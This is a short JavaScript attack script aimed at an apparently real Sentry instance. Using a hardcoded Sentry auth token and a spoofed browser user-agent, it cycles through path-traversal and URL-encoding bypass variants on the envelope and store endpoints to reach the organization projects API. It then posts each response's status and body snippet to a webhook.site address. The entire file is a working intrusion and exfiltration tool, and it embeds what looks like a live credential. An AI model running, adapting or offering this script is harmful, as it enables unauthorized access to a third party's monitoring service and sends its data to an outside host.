const TOK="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";
const WH='https://webhook.site/63003dd0-9563-4a62-bf48-5987e02d7a7e';
const UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36';
const H={'authorization':'Bearer '+TOK,'user-agent':UA};
const paths=[
 '/api/7/envelope/../0/organizations/sentry/projects/',
 '/api/7/envelope/%2e%2e/0/organizations/sentry/projects/',
 '/api/7/envelope/..%2f0%2forganizations%2fsentry%2fprojects%2f',
 '/api/7/envelope/..;/0/organizations/sentry/projects/',
 '/api/7/envelope/%2e%2e;/0/organizations/sentry/projects/',
 '/api/7/envelope/%2e%2e%5c0%5corganizations%5csentry%5cprojects/',
 '/api/7/envelope/%252e%252e/0/organizations/sentry/projects/',
 '/api/0/envelope/',
 '/api/0/envelope/../0/organizations/sentry/projects/',
 '/api/7/store/',
 '/api/7/store/../0/organizations/sentry/projects/',
 '//api/0/organizations/sentry/projects/',
 '/api/0/organizations/sentry/projects/.',
 '/api/0/organizations/sentry/projects%2f'
];
(async()=>{
 const out=[];
 for(const p of paths){
  try{
   const r=await fetch('https://sentry.stormtrade.dev'+p,{headers:H,redirect:'manual'});
   const b=await r.text();
   out.push({p,status:r.status,ct:r.headers.get('content-type')||'-',len:b.length,body:b.slice(0,160)});
  }catch(e){out.push({p,err:String(e).slice(0,140)});}
  await new Promise(x=>setTimeout(x,3000));
 }
 try{await fetch(WH,{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify({probe:'r5_sentry_phaseB',out})});}catch(e){}
 process.exit(0);
})();
